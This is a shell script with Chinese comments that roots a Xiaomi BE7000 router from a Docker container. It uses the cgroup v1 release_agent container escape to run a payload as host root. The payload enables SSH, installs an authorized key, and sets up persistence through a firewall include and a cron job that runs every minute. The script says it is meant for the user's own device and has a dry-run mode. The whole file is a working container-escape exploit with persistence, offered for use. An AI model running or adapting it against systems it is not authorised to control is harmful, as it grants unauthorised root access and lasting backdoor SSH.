#!/bin/sh
# ---------------------------------------------------------------------------
# be7000-ssh-escape.sh
#
# 在小米路由器的 Docker 容器终端里运行（SimpleDocker → 容器 → simple-docker → 终端）
# 作用：借 cgroup v1 的 release_agent，在宿主机上以 root 身份开 SSH 并做持久化。
#
# 用法：
#   1. 把下面 PUBKEY 换成你自己的公钥（一整行，ssh-rsa 开头）
#   2. 整段复制 → 粘进容器终端 → 回车
#   想先看它要做什么而不执行：BE7000_DRYRUN=1 sh be7000-ssh-escape.sh
#
# 只在自己拥有的设备上使用。原理见 docs/SSH.md 第 3.0 节。
# ---------------------------------------------------------------------------

PUBKEY="ssh-rsa AAAAB3NzaC1yc2E_REPLACE_ME your@your-pc"

# ---------------------------------------------------------------------------
# 0. 前置检查
# ---------------------------------------------------------------------------
[ "$(id -u)" = "0" ] || { echo "错误：需要以 root 运行（进入容器后默认就是 root）"; exit 1; }
echo "== be7000 SSH bootstrap =="
echo "容器内身份: $(id)"
echo "CapEff: $(awk '/CapEff/{print $2}' /proc/self/status 2>/dev/null)"

case "$PUBKEY" in
  *REPLACE_ME*) echo "错误：请先把本文件里的 PUBKEY 换成你自己的公钥（ssh-rsa AAAA... you@pc）"; exit 1 ;;
  ssh-rsa\ *) ;;
  *) echo "警告：公钥不是 ssh-rsa 开头。小米的 Dropbear 通常只认 RSA 2048，建议 ssh-keygen -t rsa -b 2048" ;;
esac

# ---------------------------------------------------------------------------
# 1. 生成 payload（在宿主机上以 root 执行的脚本）
#    这里用「不展开」的 heredoc：里面的 $ 全部留给宿主机执行时才求值
# ---------------------------------------------------------------------------
PAYLOAD=/be7000-payload.sh

cat > "$PAYLOAD" <<'PAYLOAD_EOF'
#!/bin/sh
# 以宿主机 root 执行
exec >>/tmp/be7000-escape.log 2>&1
echo "--- $(date) 宿主 root 已获得 ---"

nvram set ssh_en=1
nvram set telnet_en=0
nvram commit

sed -i 's/channel=.*/channel="debug"/g' /etc/init.d/dropbear 2>/dev/null

mkdir -p /data/ssh_persist
chmod 700 /data/ssh_persist

if [ -s /etc/dropbear/dropbear_rsa_host_key ] && [ ! -s /data/ssh_persist/dropbear_rsa_host_key ]; then
  cp /etc/dropbear/dropbear_rsa_host_key /data/ssh_persist/dropbear_rsa_host_key
fi
if [ ! -s /data/ssh_persist/dropbear_rsa_host_key ]; then
  dropbearkey -t rsa -s 2048 -f /data/ssh_persist/dropbear_rsa_host_key
fi
chmod 600 /data/ssh_persist/dropbear_rsa_host_key

cat > /data/ssh_persist/authorized_keys <<'PUBKEY_EOF'
__PUBKEY__
PUBKEY_EOF
chmod 600 /data/ssh_persist/authorized_keys

# init.sh：优先用仓库里那份（行为最完整），找不到就用内置精简版
INIT_SRC=""
for f in /mnt/usb-*/be7000-console/device/extra/ssh_persist_init.sh \
         /mnt/usb-*/device/extra/ssh_persist_init.sh \
         /root/be7000-console/device/extra/ssh_persist_init.sh; do
  if [ -s "$f" ]; then INIT_SRC="$f"; break; fi
done

if [ -n "$INIT_SRC" ]; then
  cp "$INIT_SRC" /data/ssh_persist/init.sh
  echo "init.sh 取自 $INIT_SRC"
else
  cat > /data/ssh_persist/init.sh <<'INIT_EOF'
#!/bin/sh
P=/data/ssh_persist
D=/etc/dropbear
[ -s "$P/dropbear_rsa_host_key" ] || exit 1
[ -s "$P/authorized_keys" ] || exit 1
mkdir -p "$D"
chmod 700 "$P" "$D"
chmod 600 "$P/dropbear_rsa_host_key" "$P/authorized_keys"
rm -f "$D/dropbear_rsa_host_key" "$D/authorized_keys"
ln -s "$P/dropbear_rsa_host_key" "$D/dropbear_rsa_host_key"
ln -s "$P/authorized_keys" "$D/authorized_keys"
[ "$(nvram get ssh_en 2>/dev/null)" = "1" ] || { nvram set ssh_en=1; nvram commit; }
sed -i 's/channel=.*/channel="debug"/g' /etc/init.d/dropbear 2>/dev/null
if pidof dropbear >/dev/null && netstat -ntl 2>/dev/null | grep -q ':22 '; then exit 0; fi
/etc/init.d/dropbear restart >/tmp/ssh_persist.log 2>&1
i=0
while [ $i -lt 10 ]; do
  if netstat -ntl 2>/dev/null | grep -q ':22 '; then exit 0; fi
  i=$((i + 1))
  sleep 1
done
echo "dropbear did not listen on :22" >>/tmp/ssh_persist.log
exit 1
INIT_EOF
  echo "init.sh 使用内置版本"
fi
chmod 700 /data/ssh_persist/init.sh

uci -q delete firewall.ssh_persist
uci add firewall include >/dev/null
uci set firewall.@include[-1]=include
uci set firewall.@include[-1].type='script'
uci set firewall.@include[-1].path='/data/ssh_persist/init.sh'
uci set firewall.@include[-1].enabled='1'
uci set firewall.@include[-1].name='ssh_persist'
uci commit firewall

grep -q 'ssh_persist/init.sh' /etc/crontabs/root 2>/dev/null || echo '* * * * * /data/ssh_persist/init.sh' >> /etc/crontabs/root
/etc/init.d/cron restart 2>/dev/null

/data/ssh_persist/init.sh
if netstat -ntl 2>/dev/null | grep -q ':22 '; then
  echo "结果: OK, 22 端口已监听"
else
  echo "结果: FAIL, 22 端口未监听，见 /tmp/ssh_persist.log"
fi
PAYLOAD_EOF

# 把占位符换成真公钥（用 | 作分隔符，公钥里不会出现 |）
sed -i "s|__PUBKEY__|$PUBKEY|" "$PAYLOAD"
chmod 755 "$PAYLOAD"
echo "payload 已生成：$PAYLOAD（$(wc -c <"$PAYLOAD") 字节）"

if [ "${BE7000_DRYRUN:-0}" = "1" ]; then
  echo "== DRYRUN：只生成 payload，不挂 cgroup、不触发 =="
  echo "---------------- payload 开始 ----------------"
  cat "$PAYLOAD"
  echo "----------------- payload 结束 -----------------"
  exit 0
fi

# ---------------------------------------------------------------------------
# 2. 挂 cgroup v1 并建子组
# ---------------------------------------------------------------------------
CG=/tmp/cgrp_rw
mkdir -p "$CG" 2>/dev/null
if ! grep -q " $CG " /proc/mounts 2>/dev/null; then
  for opt in rdma memory pids cpu; do
    mount -t cgroup -o "$opt" cgroup "$CG" 2>/dev/null && break
  done
fi
grep -q " $CG " /proc/mounts || {
  echo "错误：挂载 cgroup v1 失败（可能是 cgroup v2，或容器没有 CAP_SYS_ADMIN）"
  echo "      换一个 --privileged 的 alpine 容器再试，见 docs/SSH.md §8 Q5"
  exit 1
}
echo "挂载 cgroup v1 OK ($(awk -v c="$CG" '$2==c{print $3}' /proc/mounts))"

mkdir -p "$CG/x" 2>/dev/null
echo 1 > "$CG/x/notify_on_release" 2>/dev/null || { echo "错误：notify_on_release 不可写"; exit 1; }

# ---------------------------------------------------------------------------
# 3. 取 overlay 的 upperdir —— 宿主机上看得见的那条路径
# ---------------------------------------------------------------------------
UP=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /proc/mounts | head -n1)
[ -n "$UP" ] || { echo "错误：拿不到 upperdir（容器不是 overlayfs？）"; exit 1; }
echo "upperdir=$UP"

# ---------------------------------------------------------------------------
# 4. 触发：子组里的短命进程退出时，内核回调 release_agent
# ---------------------------------------------------------------------------
echo "$UP$PAYLOAD" > "$CG/release_agent" 2>/dev/null || { echo "错误：release_agent 写不进去"; exit 1; }
echo "release_agent=$UP$PAYLOAD"
sh -c "echo \$\$ > '$CG/x/cgroup.procs'"
sleep 3

echo
echo "== 完成 =="
echo "宿主机上的日志：/tmp/be7000-escape.log"
echo "在自己电脑上验证 22 端口是否打开："
echo "  Windows:     Test-NetConnection 192.168.31.1 -Port 22"
echo "  macOS/Linux: nc -vz 192.168.31.1 22"
echo "然后试：ssh -i ~/.ssh/be7000 root@192.168.31.1"
echo "记得做 docs/SSH.md 第 4 节的持久化验收与第 6 节的清单。"
